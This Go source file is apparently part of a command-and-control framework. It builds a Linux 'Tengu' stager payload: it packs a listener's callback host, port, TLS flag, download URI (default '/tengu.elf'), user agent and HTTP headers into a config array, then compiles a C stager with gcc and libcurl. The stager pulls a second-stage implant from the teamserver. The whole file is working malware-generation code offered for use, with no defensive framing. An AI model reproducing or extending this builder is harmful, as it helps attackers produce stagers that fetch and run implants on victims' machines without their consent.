package builder

import (
	"errors"
	"fmt"
	"os"
	"os/exec"
	"strconv"
	"strings"

	"Mugen/pkg/common"
	"Mugen/pkg/common/packer"
	"Mugen/pkg/handlers"
	"Mugen/pkg/logger"
	"Mugen/pkg/utils"
)

const (
	TenguStagerPayloadDir  = "TenguStager"
	TenguStagerPayloadName = "tengu-stager"
)

type TenguStagerBuilder struct {
	sourcePath    string
	outputPath    string
	CompileDir    string
	FileExtension string
	ClientId      string

	config struct {
		ListenerType   int
		ListenerConfig any
		Config         map[string]any
	}

	SendConsoleMessage func(MsgType, Message string)
}

func NewTenguStagerBuilder() *TenguStagerBuilder {
	b := new(TenguStagerBuilder)
	b.sourcePath = utils.GetTeamserverPath() + "/" + TenguPayloadDir + "/" + TenguStagerPayloadDir
	return b
}

func (b *TenguStagerBuilder) SetListener(Type int, Config any) {
	b.config.ListenerType = Type
	b.config.ListenerConfig = Config
}

func (b *TenguStagerBuilder) SetConfig(Config map[string]any) {
	b.config.Config = Config
}

func (b *TenguStagerBuilder) SetExtension(ext string) {
	b.FileExtension = ext
}

// StagerPatchConfig LE: [host:str][port:4][secure:4][uri:str][user_agent:str][header_count:4][header_i:str...]
func (b *TenguStagerBuilder) StagerPatchConfig() ([]byte, error) {
	if b.config.ListenerType != handlers.LISTENER_HTTP {
		return nil, errors.New("Tengu stager requires an HTTP(S) listener")
	}

	httpCfg := b.config.ListenerConfig.(*handlers.HTTP)

	var host string
	port := 0
	if len(httpCfg.Config.Hosts) > 0 {
		parts := strings.Split(httpCfg.Config.Hosts[0], ":")
		host = common.GetInterfaceIpv4Addr(parts[0])
		if len(parts) > 1 {
			port, _ = strconv.Atoi(parts[1])
		}
	}
	if port == 0 {
		if httpCfg.Config.PortConn != "" {
			port, _ = strconv.Atoi(httpCfg.Config.PortConn)
		}
		if port == 0 {
			port, _ = strconv.Atoi(httpCfg.Config.PortBind)
		}
	}
	if host == "" {
		host = common.GetInterfaceIpv4Addr(httpCfg.Config.HostBind)
	}

	secure := 0
	if httpCfg.Config.Secure {
		secure = 1
	}

	downloadURI := "/tengu.elf"
	if val, ok := b.config.Config["StagerURI"].(string); ok {
		if u := strings.TrimSpace(val); u != "" {
			downloadURI = u
		}
	}

	userAgent := httpCfg.Config.UserAgent
	if userAgent == "" {
		userAgent = "Mozilla/5.0"
	}

	hostHeader := httpCfg.Config.HostHeader
	if val, ok := b.config.Config["HostHeader"].(string); ok {
		if hh := strings.TrimSpace(val); hh != "" {
			hostHeader = hh
		}
	}
	reqHeaders := handlers.AgentRequestHeaders(httpCfg.Config.Headers, hostHeader)

	cfg := packer.NewPacker(nil, nil)
	cfg.AddString(host)
	cfg.AddInt(port)
	cfg.AddInt(secure)
	cfg.AddString(downloadURI)
	cfg.AddString(userAgent)
	cfg.AddInt(len(reqHeaders))
	for _, h := range reqHeaders {
		cfg.AddString(h)
	}

	return cfg.Build(), nil
}

func (b *TenguStagerBuilder) Build() bool {
	var err error

	b.CompileDir, err = os.MkdirTemp("", "tengu-stager-build-*")
	if err != nil {
		b.SendConsoleMessage("Error", "failed to create temp dir: "+err.Error())
		return false
	}

	if b.outputPath == "" {
		b.outputPath = b.CompileDir + "/" + TenguStagerPayloadName + b.FileExtension
	}

	cfg, err := b.StagerPatchConfig()
	if err != nil {
		b.SendConsoleMessage("Error", err.Error())
		return false
	}

	var sb strings.Builder
	sb.WriteByte('{')
	for i, v := range cfg {
		if i > 0 {
			sb.WriteByte(',')
		}
		sb.WriteString(fmt.Sprintf("0x%02x", v))
	}
	sb.WriteByte('}')
	array := sb.String()

	b.SendConsoleMessage("Info", fmt.Sprintf("stager config [%d bytes], URI from StagerURI / default", len(cfg)))

	src := b.sourcePath + "/stager.c"
	compileCmd := fmt.Sprintf(
		"gcc -Os -s -fPIE -pie %s '-DCONFIG_BYTES=%s' -o %s -lcurl -ldl",
		src, array, b.outputPath,
	)

	logger.Debug("Tengu stager compile: " + compileCmd)
	b.SendConsoleMessage("Info", "compiling Tengu stager")

	if !b.execCmd(compileCmd) {
		return false
	}

	b.SendConsoleMessage("Info", "finished compiling Tengu stager")
	return true
}

func (b *TenguStagerBuilder) execCmd(cmd string) bool {
	Command := exec.Command("sh", "-c", cmd)
	out, err := Command.CombinedOutput()
	if err != nil {
		logger.Error("Tengu stager compile failed: " + err.Error() + ": " + string(out))
		b.SendConsoleMessage("Error", "compile failed: "+err.Error())
		return false
	}
	return true
}

func (b *TenguStagerBuilder) GetPayloadBytes() []byte {
	data, err := os.ReadFile(b.outputPath)
	if err != nil {
		b.SendConsoleMessage("Error", "couldn't read stager: "+err.Error())
		return nil
	}
	b.SendConsoleMessage("Good", fmt.Sprintf("Tengu stager generated (%d bytes)", len(data)))
	return data
}

func (b *TenguStagerBuilder) DeletePayload() {
	os.Remove(b.outputPath)
	os.RemoveAll(b.CompileDir)
}